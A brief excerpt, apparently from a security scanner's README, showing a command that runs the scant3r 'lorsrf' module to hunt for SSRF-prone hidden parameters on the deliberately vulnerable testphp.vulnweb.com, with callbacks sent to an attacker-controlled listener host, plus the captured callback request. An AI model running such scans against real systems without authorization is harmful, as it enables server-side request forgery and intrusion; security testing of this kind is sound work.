```sh
$ echo 'http://testphp.vulnweb.com/showimage.php' | python3 scant3r.py -m lorsrf -w 100 -R -x http://yourhost.com
```
Response from Target
```
file -> hidden parameter

GET /file HTTP/1.1
Host: myhost:2020
User-Agent: curl/7.68.0
Accept: */*
```

![](https://raw.githubusercontent.com/knassar702/scant3r/master/images/ssrf.gif)